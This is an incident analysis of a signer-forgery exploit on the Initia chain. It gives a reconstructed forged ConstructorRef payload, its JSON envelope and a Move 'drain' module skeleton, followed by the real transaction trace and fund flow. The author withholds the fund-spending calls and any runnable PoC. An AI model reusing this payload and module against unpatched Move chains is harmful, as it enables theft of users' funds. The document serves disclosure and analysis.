Initia — a text simulation, and the real trace

**There is no public PoC.** The attacker's module was never published, Initia has published no
post-mortem, and the chain has been halted since block 24,692,814, so a fork-based reproduction is not
possible today even in principle. What follows is therefore two things kept strictly apart:

    §1-§3   a **simulation in text** — the payload, the envelope and the five-call chain, reconstructed
            from the four library files quoted in src.md. It is not runnable code and is not presented as
            the attacker's code.
    §4      the **real transaction** — hashes, timings and amounts, which are fact.

================================================================================
§1  Off-chain: the 41 bytes that should not exist
================================================================================

`ConstructorRef` is, in BCS:

    field        type        bytes   value in the forgery
    self         address     32      the victim address, left-padded
    can_delete   bool         1      0x00 (or 0x01 — nothing downstream reads it on this path)
    version      u64          8      0x0000000000000000 — forged, and never compared to anything
    ------------------------------------------------------------------------------------------
    total                    41

Nobody needs Move to compute this. Take the 32-byte account address, append one byte, append eight zero
bytes, hex-encode: an 82-character string.

    self = 0x1111…1111                (illustrative; the real victims are the eight Initia addresses)
    hex  = 1111…111100 0000000000000000
           \_______32 bytes______/\_/\_____8 bytes_____/

================================================================================
§2  The envelope
================================================================================

`Any` is `{ type_name: String, data: vector<u8> }`, and this stdlib's JSON encoding renders a
`vector<u8>` as a hex string — the module's own test asserts `vector[1,2,3]` ⇄ `"010203"` — so the whole
forgery is one JSON object:

    {"type_name":"0x1::object::ConstructorRef","data":"1111…11110000000000000000"}

`type_name` must equal, byte for byte, what `type_info::type_name<ConstructorRef>()` produces. That is
not a secret: it is printed by every legitimate `Any` in the system and by any view function, so an
attacker reads it once and copies it.

================================================================================
§3  The five calls (simulation — reconstructed, not the attacker's code)
================================================================================

    module attacker::forge {
        use initia_std::json;
        use initia_std::copyable_any::{Self, Any};
        use initia_std::object::{Self, ConstructorRef};

        const PAYLOAD: vector<u8> =
            b"{\"type_name\":\"0x1::object::ConstructorRef\",\"data\":\"1111..11110000000000000000\"}";

        /// One forged reference, one signer, any address.
        fun signer_for(victim: address): signer {
            // 1. json::unmarshal<T: drop> builds ANY struct with drop — `Any` qualifies.
            let envelope: Any = json::unmarshal<Any>(PAYLOAD);
            // 2. unpack compares `type_info::type_name<T>()` against the attacker-written string.
            let forged: ConstructorRef = copyable_any::unpack<ConstructorRef>(envelope);
            // 3. no existence check, no version check — just create_signer(ref.self).
            object::generate_signer(&forged)
        }

        public entry fun drain(victims: vector<address>, sink: address) {
            let i = 0;
            let n = vector::length(&victims);
            while (i < n) {
                let s = signer_for(*vector::borrow(&victims, i));
                // with a signer the rest is ordinary Move: withdraw, transfer, approve
                i = i + 1;
            };
        }
    }

The exact shape of step 4 depends on the protocol modules holding the funds — a reserve account for the
USDC.n migration, a collateral vault for iUSD — but every one of them gates on `&signer` and nothing
else, which is the point: `signer` *is* the authorisation model, throughout the framework.

Step 5, the one that cost the most: the same primitive applied to the governance address, to call the
function that sets the outbound rate limit on the USDC route — the 20%-per-hour cap added after the
November incident. A cap enforced by a signer is not a cap if signers can be manufactured.

Why each of the three checks fails:

    "pack requires drop+store+copy"   irrelevant — the attacker never called pack
    "type_name must match"            it does; the attacker wrote the matching string
    "from_bytes is public(friend)"    the friend is copyable_any, which is exactly the function called

================================================================================
§4  The real trace (fact)
================================================================================

    12:46:56 UTC   one transaction from the attacker module; signers used for eight Initia addresses
    12:48:35 UTC   CCTP mints 3,474,652.61 USDC to 0xf206d92e23036fd89a7afbf2e5534f98d2aa941a (Ethereum)
    12:4x UTC      four swaps through Velora's Augustus V6.2 router — 1,000,000 + 1,000,000 + 1,000,000
                   + ~474,666 USDC — into 3,474,627.27 DAI
    12:52:11 UTC   last swap recorded
    12:56:45 UTC   L1 halts at block 24,692,814

    source of funds   ~2,025,627 USDC   reserve backing the USDC.n → USDC (Injective) migration
                      ~1,449,025 USDC   iUSD collateral vault
                      remainder         six further addresses, dust

    tx          B64042D2157C3ECD8D4CA0D2E36B82531970E000A56FDEB2B32663A0726C8F21 (interwoven-1)
    attacker    init17grdjt3rqdha3xn6l0ew2560nrf249q6u407pe
                0xf206d92e23036fd89a7afbf2e5534f98d2aa941a (Ethereum)
    victim      init1374e0zlq3xul8vxvjv62uf64sw6umv7sg48ht94v5fe5q58s6rss5n5vz2 (USDC.n reserve)

    15:36:11 UTC   on-chain message to the attacker from 0x49FDe775b458EED9C89F91e966956004540F4B0F0:
                   discuss the bug, return part of the funds, no legal action, anonymity
    deadline       2026-12-17 15:30 UTC

Eight minutes and ten seconds after the funds landed on Ethereum, they were DAI — an asset with no issuer
that can freeze them. The halt was four minutes too late to matter for the money; it mattered only for
what was still on Initia.

================================================================================
§5  What a real PoC would look like, and why we did not write one

    a fork of interwoven-1 at a block before 24,692,814, plus the initia MoveVM CLI to publish a module
    and run an entry function — the same method the attacker used

    the module above, with the eight victim addresses and the protocol calls that spend from them

We are not writing the second half. The chain is halted, the funds are on Ethereum, and a working module
against an unpatched stdlib is a weapon with a two-day-old target. The reconstruction above is enough to
show the bug is real: three function signatures and one string comparison are the entire proof.
